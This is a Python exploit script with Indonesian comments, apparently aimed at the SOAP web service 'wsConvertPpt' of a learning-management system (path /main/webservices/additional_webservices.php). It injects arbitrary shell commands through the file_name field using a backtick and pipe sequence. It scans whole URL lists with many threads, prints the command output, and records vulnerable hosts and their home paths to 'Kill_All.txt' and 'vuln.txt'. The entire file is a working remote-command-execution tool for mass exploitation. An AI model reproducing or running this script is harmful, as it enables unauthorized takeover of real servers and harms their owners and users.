import argparse
import warnings
import requests
import xml.etree.ElementTree as ET
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import Fore, Style, init

# Inisialisasi colorama
init(autoreset=True)

warnings.filterwarnings("ignore")

def create_payload(url, command):
    """Membuat payload XML untuk SOAP request."""
    return f'''<?xml version="1.0" encoding="UTF-8"?>
    <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" xmlns:ns1="{url}"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema"
    xmlns:ns2="http://xml.apache.org/xml-soap" xmlns:SOAP-ENC="http://schemas.xmlsoap.org/soap/encoding/"
    SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
        <SOAP-ENV:Body>
            <ns1:wsConvertPpt>
                <param0 xsi:type="ns2:Map">
                    <item>
                        <key xsi:type="xsd:string">file_data</key>
                        <value xsi:type="xsd:string"></value>
                    </item>
                    <item>
                        <key xsi:type="xsd:string">file_name</key>
                        <value xsi:type="xsd:string">`{{}}`.pptx'|" |{command}||a #</value>
                    </item>
                    <item>
                        <key xsi:type="xsd:string">service_ppt2lp_size</key>
                        <value xsi:type="xsd:string">720x540</value>
                    </item>
                </param0>
            </ns1:wsConvertPpt>
        </SOAP-ENV:Body>
    </SOAP-ENV:Envelope>'''

def kill_all(url, command):
    """Mengirimkan payload ke server dan memeriksa respons untuk kerentanan."""
    payload = create_payload(url, command)
    try:
        response = requests.post(
            f'{url}/main/webservices/additional_webservices.php',
            data=payload,
            headers={'Content-Type': 'text/xml; charset=utf-8'},
            verify=False,
            timeout=7
        )
    except requests.exceptions.RequestException as e:
        print(f"{Fore.RED}[Error]{Style.RESET_ALL} Tidak dapat terhubung ke {url}: {e}")
        return None

    if response.status_code == 200 and "wsConvertPptResponse" in response.text:
        try:
            root = ET.fromstring(response.text)
            return_tag = root.find('.//return')
            if return_tag is not None:
                content = return_tag.text
                print(f"{Fore.GREEN}[Success] {urlparse(url).netloc} berhasil!{Style.RESET_ALL} Hasil eksekusi: {content}")

                # Simpan ke vuln.txt jika ada path yang ditemukan
                if "files" in content:
                    start = content.find("/home/")
                    end = content.find(";", start)
                    if start != -1 and end != -1:
                        path = content[start:end]
                        with open('vuln.txt', "a+") as vuln_file:
                            vuln_file.write(f"{urlparse(url).netloc} => {path}\n")

                with open('Kill_All.txt', "a+") as file:
                    file.write(url + "\n")

            else:
                print(f"{Fore.YELLOW}[Info] {urlparse(url).netloc} respons diterima tetapi tanpa hasil eksekusi.{Style.RESET_ALL}")

            return url
        except ET.ParseError as e:
            print(f"{Fore.RED}[Error]{Style.RESET_ALL} Tidak dapat mem-parsing XML dari {url}: {e}")
    else:
        print(f"{Fore.MAGENTA}[False] Tidak ada kerentanan atau eksekusi gagal: {url}{Style.RESET_ALL}")
    return None

def main():
    parser = argparse.ArgumentParser(description="SOAP Exploit Tester")
    parser.add_argument("-u", "--url", help="URL lengkap (http/https)", required=False)
    parser.add_argument("-f", "--file", help="File berisi daftar URL", required=False)
    parser.add_argument("-c", "--command", help="Perintah untuk dieksekusi", default="whoami")
    parser.add_argument("-t", "--threads", help="Jumlah thread yang digunakan", type=int, default=10)
    args = parser.parse_args()

    if args.url is None and args.file is None:
        print(f"{Fore.RED}[Error]{Style.RESET_ALL} Harus menyediakan URL (-u) atau file (-f).")
        return

    if args.file:
        try:
            with open(args.file, "r") as file:
                urls = [line.strip() for line in file]
        except FileNotFoundError:
            print(f"{Fore.RED}[Error]{Style.RESET_ALL} File {args.file} tidak ditemukan.")
            return
    else:
        urls = [args.url]

    valid_urls = [url for url in urls if url.startswith(('http://', 'https://'))]
    invalid_urls = set(urls) - set(valid_urls)

    if invalid_urls:
        for invalid_url in invalid_urls:
            print(f"{Fore.RED}[Error]{Style.RESET_ALL} URL tidak valid: {invalid_url}")

    print(f"{Fore.CYAN}Memulai pengujian dengan {args.threads} thread...{Style.RESET_ALL}")

    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = {executor.submit(kill_all, url, args.command): url for url in valid_urls}

        for future in as_completed(futures):
            url = futures[future]
            try:
                result = future.result()
                if result:
                    print(f"{Fore.GREEN}[Success] URL selesai: {result}{Style.RESET_ALL}")
            except Exception as e:
                print(f"{Fore.RED}[Error] {Style.RESET_ALL} Kesalahan pada {url}: {e}")

if __name__ == "__main__":
    main()
